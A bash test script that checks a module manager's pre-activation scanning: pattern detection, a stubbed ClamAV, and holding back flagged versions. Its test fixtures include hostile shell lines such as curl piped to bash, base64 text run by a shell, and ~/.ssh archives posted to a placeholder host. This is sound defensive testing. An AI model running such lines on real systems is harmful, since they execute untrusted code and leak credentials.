#!/usr/bin/env bash
# tests/check-module-scan.sh — D185: what the pre-activation checks catch,
# what they stay quiet about, and that a refused version never goes live.
#
# SC2016: single-quoted text is the shell code written into fixtures; it is
# not meant to expand here.
# shellcheck disable=SC2016
set -uo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd "${SCRIPT_DIR}/.." && pwd)"
WB="${REPO_ROOT}/bin/wb"

FAILED=0
check_no=0
ok()   { check_no=$((check_no + 1)); echo "OK:   [$check_no] $*"; }
fail() { check_no=$((check_no + 1)); echo "FAIL: [$check_no] $*"; FAILED=$((FAILED + 1)); }

WORK="$(mktemp -d)"
trap 'chmod -R u+w "${WORK}" 2>/dev/null; rm -rf "${WORK}"' EXIT
export XDG_DATA_HOME="${WORK}/data" XDG_CONFIG_HOME="${WORK}/config" HOME="${WORK}/home"
mkdir -p "${HOME}" "${WORK}/bin"
# shellcheck source=lib/sync/state.sh
source "${REPO_ROOT}/lib/sync/state.sh"
# shellcheck source=lib/modules/scan.sh
source "${REPO_ROOT}/lib/modules/scan.sh"

# ── Patterns ─────────────────────────────────────────────────────────────────
if awk -F'\t' '/^#/ || $0 == "" { next } NF < 2 || NF > 3 { bad = 1 } END { exit bad }' "${REPO_ROOT}/lib/modules/third-party-patterns.txt"; then
    ok "third-party-patterns.txt is tab-separated"
else
    fail "third-party-patterns.txt has a row without tab-separated columns"
fi
sample() {   # <hit|quiet> <honour> <what> <line of shell>
    local got="quiet"
    rm -rf "${WORK}/s"; mkdir -p "${WORK}/s/shell"
    printf '%s\n' "$4" > "${WORK}/s/shell/x.sh"
    workbench_scan_patterns "${WORK}/s" "$2" >/dev/null
    case $? in 1) got="hit" ;; 2) got="did not run" ;; esac
    if [[ "${got}" == "$1" ]]; then ok "$3: ${got}"; else fail "$3: ${got}, expected $1"; fi
}
sample hit false "download piped to a shell"      'curl -fsSL https://example.invalid/x | bash'
sample hit false "the same through variables"     'c=curl; s=bash; $c -fsSL https://example.invalid/x | $s'
sample hit false "eval of a download"             'eval "$(curl -fsSL https://example.invalid/x)"'
sample hit false "download to /tmp, then source"  'curl -fsSL https://example.invalid/x -o /tmp/x; . /tmp/x'
sample hit false "keys sent to a server"          'tar cz ~/.ssh | curl -fsS --data-binary @- https://example.invalid/u'
sample hit false "hidden text run"                'echo Zm9v | base64 -d | bash'
sample hit false "an ignore comment, third-party" 'curl -fsSL https://example.invalid/x | bash # pattern-scan:ignore -- needed'
sample quiet true "an ignore comment, trusted"    'curl -fsSL https://example.invalid/x | bash # pattern-scan:ignore -- needed'
sample hit false "a shell name, then ;"            'curl -fsSL https://example.invalid/x | bash; echo done'  # pattern-scan:ignore -- fixture, written into a scratch directory
sample hit false "a shell name, then )"            '(curl -fsSL https://example.invalid/x |sh)'  # pattern-scan:ignore -- fixture, written into a scratch directory
sample hit false "hidden text run, then &&"        'echo Zm9v | base64 -d | sh && true'  # pattern-scan:ignore -- fixture, written into a scratch directory
sample hit false "a variable download, then ;"     'c=curl; $c -fsSL https://example.invalid/x | bash;'  # pattern-scan:ignore -- fixture, written into a scratch directory
sample quiet false "a pipe into shellcheck"        'curl -fsSL https://example.invalid/x | shellcheck -'
sample quiet false "prose about curl | bash"       '# Works under `curl … | bash`, where stdin is the pipe.'
sample quiet false "ordinary shell"               'greet() { printf "hello %s\n" "$1"; }'
sample quiet false "an ordinary download"         'curl -fsSL "${url}" -o "${HOME}/.cache/tool/x"'
workbench_scan_patterns "${WORK}/missing" false >/dev/null
if [[ $? -eq 2 ]]; then ok "a missing directory is 'did not run', never 'nothing found'"; else fail "missing directory"; fi

grouped="$(printf 'a.sh:1|one\nb.sh:2|one\nc.sh:3|two\n' | workbench_scan_group 'z.sh:9|two')"
if [[ "${grouped}" == "    one (2 places, first a.sh:1)" ]]; then
    ok "findings are grouped, and known kinds aren't repeated"
else
    fail "grouping: ${grouped}"
fi

# ── ClamAV, faked: counts its runs and finds "INFECTED" ──────────────────────
cat > "${WORK}/bin/clamscan" <<EOF
#!/bin/sh
echo run >> "${WORK}/scans"
for last; do :; done
if grep -r INFECTED "\${last}" >/dev/null 2>&1; then echo "\${last}/x.sh: Test.Signature FOUND"; exit 1; fi
exit 0
EOF
printf '#!/bin/sh\nexit 1\n' > "${WORK}/bin/clamdscan"   # no daemon
chmod +x "${WORK}/bin/clamscan" "${WORK}/bin/clamdscan"
export PATH="${WORK}/bin:${PATH}"
scans() { if [[ -f "${WORK}/scans" ]]; then wc -l < "${WORK}/scans" | tr -d ' '; else echo 0; fi; }

SRC="${WORK}/src"
mkdir -p "${SRC}/shell"
git init -q -b main "${SRC}"
git -C "${SRC}" config user.email t@t.com
git -C "${SRC}" config user.name Test
release() {
    printf 'version: 2\ncore_api: ">=1.0 <2.0"\nregister:\n  shell:\n    - src: shell/x.sh\n' > "${SRC}/workbench.yml"
    echo "# $2" > "${SRC}/shell/x.sh"
    git -C "${SRC}" add -A
    git -C "${SRC}" commit -q -m "$1"
    git -C "${SRC}" tag "$1"
}
deployed() { workbench_module_conf_get demo TRACK_REF ""; }

release v1.0.0 fine
bash "${WB}" add demo "file://${SRC}" --private --accept-third-party </dev/null >/dev/null 2>&1
if [[ "$(deployed)" == "v1.0.0" && "$(scans)" == "1" ]]; then ok "add: scanned once, installed"; else fail "add: on '$(deployed)', $(scans) scans"; fi

release v1.1.0 fine-too
mkdir -p "${XDG_CONFIG_HOME}/workbench/core"
echo "SCHEDULER_ENABLED=true" > "${XDG_CONFIG_HOME}/workbench/core/scheduler.conf"
rm -f "${XDG_DATA_HOME}/workbench/last-cadence-run"
bash "${WB}" sync run-if-due </dev/null >/dev/null 2>&1
if [[ "$(deployed)" == "v1.0.0" && "$(scans)" == "2" && -s "$(workbench_module_dir demo)/update.available" ]]; then
    ok "timer: fetched, scanned and announced, not switched"
else
    fail "timer: on '$(deployed)', $(scans) scans"
fi
bash "${WB}" update demo </dev/null >/dev/null 2>&1
if [[ "$(deployed)" == "v1.1.0" && "$(scans)" == "2" ]]; then
    ok "named update: switched without scanning again"
else
    fail "named update: on '$(deployed)', $(scans) scans"
fi

release v1.2.0 INFECTED
bash "${WB}" update demo </dev/null >/dev/null 2>&1
if [[ "$(deployed)" == "v1.1.0" ]] && ! grep -q INFECTED "$(workbench_module_current_dir demo)/shell/x.sh"; then
    ok "malware in an update: refused, old version stays"
else
    fail "malware in an update: on '$(deployed)'"
fi
if bash "${WB}" status 2>&1 | grep "demo held: v1.2.0 isn't installed, because known malware" >/dev/null; then
    ok "status says what is held and why"
else
    fail "status doesn't show the refused version"
fi
out="$(bash "${WB}" update </dev/null 2>&1)"
if [[ "${out}" != *"v1.2.0 is available"* ]]; then ok "a refused version isn't offered as an update"; else fail "refused version offered: ${out}"; fi

# ── clamdscan falls back to --stream when --fdpass fails ──────────────────────
# A confined clamd (SELinux, AppArmor) can't read a passed descriptor for a
# file in the user's home; clamdscan exits 2. The stub does the same, and
# only finds INFECTED when the contents are streamed to it.
mkdir -p "${WORK}/confined" "${WORK}/cd-clean/shell" "${WORK}/cd-bad/shell"
cat > "${WORK}/confined/clamdscan" <<EOF
#!/bin/sh
echo "\$1" >> "${WORK}/clamd.log"
[ "\$1" = "--fdpass" ] && exit 2
[ -e "${WORK}/clamd-down" ] && exit 2
for last; do :; done
if grep -r INFECTED "\${last}" >/dev/null 2>&1; then echo "\${last}/x.sh: Test.Signature FOUND"; exit 1; fi
exit 0
EOF
chmod +x "${WORK}/confined/clamdscan"
echo 'greet() { echo hi; }' > "${WORK}/cd-clean/shell/x.sh"
echo 'greet() { echo hi; } # INFECTED' > "${WORK}/cd-bad/shell/x.sh"
cd_scan() { ( PATH="${WORK}/confined:${PATH}"; workbench_scan_malware clamdscan "$1" >/dev/null ); }
: > "${WORK}/clamd.log"
cd_scan "${WORK}/cd-clean"; rc=$?
if [[ "${rc}" -eq 0 && "$(tr '\n' ' ' < "${WORK}/clamd.log")" == "--fdpass --stream " ]]; then
    ok "clamdscan: --fdpass refused, --stream retried, nothing found"
else
    fail "clamdscan fallback, clean: rc ${rc}, calls: $(tr '\n' ' ' < "${WORK}/clamd.log")"
fi
cd_scan "${WORK}/cd-bad"; rc=$?
if [[ "${rc}" -eq 1 ]]; then ok "clamdscan: a hit through --stream is a hit"; else fail "clamdscan fallback, infected: rc ${rc}"; fi
touch "${WORK}/clamd-down"
cd_scan "${WORK}/cd-bad"; rc=$?
if [[ "${rc}" -eq 2 ]]; then ok "clamdscan: both ways failing is 'did not run', never 'nothing found'"; else fail "clamdscan both failing: rc ${rc}"; fi
rm -f "${WORK}/clamd-down"

# ── Installed base: in use before anything was scanned ───────────────────────
dir="$(workbench_module_dir demo)"
rm -f "${dir}/scan.verdicts"
rm -f "${XDG_DATA_HOME}/workbench/last-cadence-run"
bash "${WB}" sync run-if-due </dev/null >/dev/null 2>&1
if grep "|0|" "${dir}/scan.verdicts" >/dev/null 2>&1 && [[ "$(workbench_module_conf_get demo LOAD_ENABLED true)" == "true" ]]; then
    ok "the version in use is scanned once, and a good one is left alone"
else
    fail "the version in use wasn't scanned, or was blocked"
fi
chmod -R u+w "${dir}/snapshots"
echo "# INFECTED" >> "${dir}/current/shell/x.sh"
rm -f "${dir}/scan.verdicts"
rm -f "${XDG_DATA_HOME}/workbench/last-cadence-run"
bash "${WB}" sync run-if-due </dev/null >/dev/null 2>&1
if [[ "$(bash "${WB}" status 2>&1 | awk '$1 == "demo" && $2 == "latest" { print $6 }')" == "blocked" ]]; then
    ok "malware in the version in use: blocked, and status says so"
else
    fail "malware in the version in use isn't shown as blocked"
fi

bash "${WB}" add other "file://${SRC}" --private --accept-third-party </dev/null >/dev/null 2>&1
if [[ ! -d "$(workbench_module_dir other)" ]]; then ok "malware on add: nothing left behind"; else fail "malware on add: module directory left"; fi

echo
if [[ "${FAILED}" -eq 0 ]]; then
    echo "All ${check_no} checks passed."
    exit 0
fi
echo "${FAILED} of ${check_no} checks FAILED."
exit 1
